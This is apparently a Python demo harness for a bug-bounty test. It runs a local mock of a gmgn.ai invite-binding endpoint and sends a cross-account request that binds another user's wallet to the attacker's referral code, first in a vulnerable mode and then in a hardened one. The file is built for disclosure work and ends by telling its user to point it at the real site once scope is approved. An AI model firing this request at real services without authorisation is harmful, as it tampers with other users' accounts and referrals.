"""Single-process demo: spins up the mock in-process, runs the harness
against it in both HARDENED and VULNERABLE mode, prints the full flow.

Everything is localhost, nothing touches gmgn.ai. Purpose: prove the
harness fires the exact right request shape and show you what a
"hardened" outcome vs a "vulnerable" outcome look like on the wire.
"""
from __future__ import annotations

import asyncio
import base64
import json
import sys

import aiohttp
from aiohttp import web
from aiohttp.test_utils import TestServer

# Bring the mock server's app factory in from the same directory
sys.path.insert(0, str(__import__("pathlib").Path(__file__).resolve().parent))
from mock_gmgn import make_app

MOCK_JWT_A = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9." + \
    base64.urlsafe_b64encode(
        json.dumps({"user_id": "USER_A", "aud": "mock/access"}).encode()
    ).rstrip(b"=").decode() + ".mocksig"

MOCK_JWT_B = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9." + \
    base64.urlsafe_b64encode(
        json.dumps({"user_id": "USER_B", "aud": "mock/access"}).encode()
    ).rstrip(b"=").decode() + ".mocksig"

WALLET_A = "0xAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
WALLET_B = "0xBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB"
CODE_A = "CODE_A"


async def post(session, url, body, token):
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json",
    }
    async with session.post(url, json=body, headers=headers) as r:
        return r.status, await r.json()


async def get(session, url, token=""):
    headers = {"Authorization": f"Bearer {token}"} if token else {}
    async with session.get(url, headers=headers) as r:
        return r.status, await r.json()


async def run_flow(mode: str) -> dict:
    print("\n" + "=" * 76)
    print(f" DEMO — MODE: {mode.upper()}")
    print("=" * 76)
    print(f"Simulating what happens when gmgn's server is {mode!r}.")

    app = make_app(mode)
    server = TestServer(app)
    await server.start_server()
    base = f"http://{server.host}:{server.port}"
    print(f"mock server: {base}")

    outcome = {"mode": mode}
    try:
        async with aiohttp.ClientSession() as s:
            # [1] Positive control: user A binds their own wallet
            print(f"\n[1/3] POST /tapi/v1/fourmeme/bind_invite")
            print(f"      Auth:  Bearer <JWT_A> (user_id=USER_A)")
            print(f"      Body:  {{chain:bsc, from_address:{WALLET_A[:10]}..., "
                    f"invite_code:{CODE_A}}}")
            status, d = await post(
                s, f"{base}/tapi/v1/fourmeme/bind_invite",
                {"chain": "bsc", "from_address": WALLET_A,
                 "invite_code": CODE_A}, MOCK_JWT_A,
            )
            print(f"      → status={status}  code={d.get('code')}  "
                    f"msg={d.get('msg')}")
            outcome["positive_control"] = {"status": status, "code": d.get("code")}

            # [2] Attack: user A tries to bind user B's wallet
            print(f"\n[2/3] POST /tapi/v1/fourmeme/bind_invite  "
                    f"(cross-account attempt)")
            print(f"      Auth:  Bearer <JWT_A> (user_id=USER_A)")
            print(f"      Body:  {{chain:bsc, from_address:{WALLET_B[:10]}... "
                    f"(NOT owned by A), invite_code:{CODE_A}}}")
            status, d = await post(
                s, f"{base}/tapi/v1/fourmeme/bind_invite",
                {"chain": "bsc", "from_address": WALLET_B,
                 "invite_code": CODE_A}, MOCK_JWT_A,
            )
            print(f"      → status={status}  code={d.get('code')}  "
                    f"msg={d.get('msg')}")
            outcome["attack_attempt"] = {"status": status, "code": d.get("code"),
                                          "msg": d.get("msg")}

            # [3] Verify via mock state inspection
            print(f"\n[3/3] GET /mock/state  (peek at server DB — "
                    f"in real gmgn we'd read user B's own invitation info)")
            status, d = await get(s, f"{base}/mock/state")
            bindings = d.get("wallet_referrer", {})
            print(f"      → wallet_referrer state:")
            for wallet, code in bindings.items():
                marker = " ← ATTACK SUCCEEDED" if wallet == WALLET_B and code == CODE_A else ""
                print(f"        {wallet[:14]}...  →  {code}{marker}")
            outcome["final_state"] = bindings

            # Verdict
            attack_succeeded = (outcome["attack_attempt"]["code"] == 0 and
                                  bindings.get(WALLET_B) == CODE_A)
            outcome["verdict"] = (
                "VULNERABLE_CONFIRMED" if attack_succeeded else "HARDENED_CONFIRMED"
            )
            print(f"\n>>> VERDICT: {outcome['verdict']}")
            if attack_succeeded:
                print(">>> This is what a REAL BUG would look like when you run")
                print(">>> the harness against gmgn.ai after HackenProof approval.")
                print(">>> You would file the report at this point.")
            else:
                print(">>> This is what a HARDENED endpoint looks like — the")
                print(">>> server correctly rejected the cross-account attempt.")
                print(">>> If gmgn's real endpoint responds this way, the bug")
                print(">>> doesn't exist and there's nothing to disclose.")
    finally:
        await server.close()
    return outcome


async def main() -> None:
    results = []
    results.append(await run_flow("vulnerable"))
    results.append(await run_flow("hardened"))

    print("\n\n" + "=" * 76)
    print(" SUMMARY — what the harness told us in both simulated worlds")
    print("=" * 76)
    for r in results:
        print(f"\n  mode={r['mode']:<12} verdict={r['verdict']}")
        print(f"     positive_control: code={r['positive_control']['code']}")
        print(f"     attack_attempt:   code={r['attack_attempt']['code']} "
                f"msg={r['attack_attempt']['msg']}")
    print("\nHarness is proven end-to-end against both possible server behaviors.")
    print("Swap the base URL from http://<mock> to https://gmgn.ai the")
    print("moment HackenProof scope is confirmed and use YOUR two accounts.")


if __name__ == "__main__":
    asyncio.run(main())
